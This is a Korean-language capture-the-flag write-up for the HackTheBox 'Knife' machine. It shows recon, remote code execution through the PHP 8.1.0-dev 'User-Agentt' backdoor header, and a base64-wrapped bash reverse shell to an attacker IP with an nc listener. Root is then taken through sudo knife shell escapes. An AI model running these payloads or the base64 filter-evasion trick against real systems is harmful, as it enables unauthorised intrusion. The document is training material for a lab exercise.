 
  # Knife

| | |
|---|---|
| **Platform** | HackTheBox |
| **Type** | Machine |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release** | 2026-12-19 |
| **Solved** | 2026-12-19 |
| **Status** | Retired |
| **IP** | `10.129.122.38` |

---

## TL;DR

```
Recon(nmap) → PHP 8.1.0-dev 백도어(User-Agentt 헤더 RCE) → james 쉘 → sudo knife 로 root
```

```
> ip=10.129.122.38
> echo $ip
```

## 1. How many TCP ports are open on Knife?

```shell
> nmap -p- --min-rate 1000 -oA full $ip
```

- answer : 2 (22/SSH, 80/HTTP)

## 2. What version of PHP is running on the webserver?

```shell
ffuf -u http://10.129.123.28/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

ffuf 결과에서 index.php라는 경로를 찾았습니다. 해당 경로로 요청을 보내보겠습니다.

```shell
curl -I 10.129.123.28/index.php
```

![[Pasted image 20261220221122.png]]

X-Powered-By라는 헤더에 PHP/8.1.0-dev라는 서버 정보를 볼 수 있었습니다.

- answer : 8.1.0-dev

## 3. What HTTP request header can be added to get code execution in this version of PHP?

2번의 결과를 바탕으로 인터넷에 해당 취약점을 검색해 보면 exploit-db에서 `User-Agentt`라는 헤더 데이터를 이용해서 RCE 취약점을 발생시키는 것을 볼 수 있습니다.

PHP 8.1.0-dev 버전은 소스에 백도어가 심어진 채로 배포된 적이 있는데, `User-Agentt: zerodiumsystem("명령")` 형태로 헤더를 보내면 그 명령이 서버에서 `system()`으로 실행됩니다.

![[Pasted image 20261220221028.png]]

- answer : User-Agentt

## 4. What user is the web server running as?

exploit-db에 있는 shell script(파이썬)를 이용해서 서버에 원격 명령 실행을 진행하겠습니다. 이 스크립트는 명령을 하나씩 `User-Agentt` 헤더에 담아 curl로 보내는 **의사(pseudo) 쉘**입니다.

![[Pasted image 20261220221658.png]]

```shell
# shell.py 에서
id
# uid=1000(james) gid=1000(james) groups=1000(james)
```

- answer : james

### Foothold — 안정적인 리버스 쉘로 전환 (base64)

`shell.py`는 명령을 한 줄씩만 보내는 불편한 쉘이라, 제대로 된 리버스 쉘로 올립니다.
그런데 리버스 쉘 페이로드(`bash -i >& /dev/tcp/...`)를 그대로 보내면 `no input specified` 에러가 납니다.
명령이 **헤더 → PHP 문자열 `zerodiumsystem("...")` → sh 해석**의 여러 단계를 거치는데, 그 과정에서
`>`, `&`, 공백, 따옴표 같은 특수문자가 중간 단계에서 먼저 소비/절단돼 명령이 비어버리기 때문입니다.

그래서 특수문자가 전혀 없는 **base64**로 감싸서 보냅니다. base64 문자열(`A-Z a-z 0-9 + / =`)은
어떤 중간 파서도 특별하게 해석하지 않으므로 그대로 통과하고, **마지막 단계(피해자 bash)에서만 디코딩**되어
원래 명령이 복원됩니다.

```shell title:'① 공격자 서버 — 페이로드 인코딩'
echo 'bash -i >& /dev/tcp/10.10.14.X/1234 0>&1' | base64 -w0
# 예: YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC5YLzEyMzQgMD4mMQ==
```

```shell title:'② 공격자 서버 — 리스너'
nc -lvnp 1234
```

```shell title:'③ shell.py 로 전송 (피해자 측에서 실행될 명령)'
echo <base64 script> | base64 -d | bash
```

→ shell.py가 멈추는 순간 리스너 창에 james 쉘이 떨어집니다. 이후 TTY 안정화:

```shell
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → export TERM=xterm
```

## 5. Submit User Flag. Submit the flag located in the james user's home directory.

리버스 쉘(james)에서 홈 디렉터리의 플래그를 읽습니다.

```shell
cat /home/james/user.txt
```

- answer : `<user.txt hash — 실제 값으로 교체>`

## 6. What is the full path to the binary on this machine that james can run as root?

```shell
sudo -l
```

![[Pasted image 20261220221751.png]]

james 계정이 `/usr/bin/knife`를 **NOPASSWD**로 root 권한 실행할 수 있다는 것을 확인했습니다.

- answer : /usr/bin/knife

## 7. Privilege Escalation — root

`knife`는 Chef의 CLI 도구로, 임의의 Ruby 코드를 실행하거나 에디터를 띄울 수 있어 GTFOBins에
쉘 탈출 기법이 등록되어 있습니다. root로 `knife`를 실행할 수 있으므로 그대로 root 쉘을 얻습니다.

```shell title:'방법 A — knife exec (가장 간단)'
sudo knife exec -E 'exec "/bin/sh"'
id
# uid=0(root) gid=0(root) groups=0(root)
```

```shell title:'방법 B — 에디터(-e vi) 탈출'
sudo knife data bag create 1 2 -e vi
# vi가 열리면
:!/bin/sh
id
```

## Flags

### User Flag

```shell
cat /home/james/user.txt
```

```
<user.txt hash — 실제 값으로 교체>
```

### Root Flag

```shell
sudo knife exec -E 'exec "/bin/sh"'
cat /root/root.txt
```

```
<root.txt hash — 실제 값으로 교체>
```

## Credentials

| User | Password / Hash | Source |
|:-----|:----------------|:-------|
| james | NONE | PHP 8.1.0-dev User-Agentt 백도어 RCE |
| root | NONE | `sudo knife` (NOPASSWD GTFOBins) |

## Lessons Learned

- **PHP 8.1.0-dev 백도어**: 공급망 공격으로 소스에 심긴 백도어. `User-Agentt` 헤더의 `zerodiumsystem("cmd")`로 RCE.
- **base64로 페이로드 감싸기 (중요)**: 명령이 여러 파서(헤더 → PHP 문자열 → sh)를 거칠 때
  `> & | ; 공백 "` 등 특수문자가 중간에서 소비·절단되어 실패한다. base64 문자열은 특수문자가 없어
  모든 중간 단계를 그대로 통과하고, **최종 목적지(bash)에서만 `base64 -d`로 복원**되므로 깨지지 않는다.
  → RCE에서 리버스 쉘 보낼 때의 국룰.
- **`curl -I`**: HEAD 요청으로 응답 헤더만 확인(`X-Powered-By`로 백엔드 버전 식별).
- **GTFOBins**: `sudo -l`에 걸린 바이너리는 GTFOBins에서 쉘 탈출 기법을 먼저 찾아본다 (여기선 `knife`).

## References

- PHP 8.1.0-dev Backdoor RCE — Exploit-DB #49933 : https://www.exploit-db.com/exploits/49933
- GTFOBins - knife : https://gtfobins.github.io/gtfobins/knife/
- PHP git 공급망 백도어 사건 (2021-03) : https://news-web.php.net/php.internals/113838
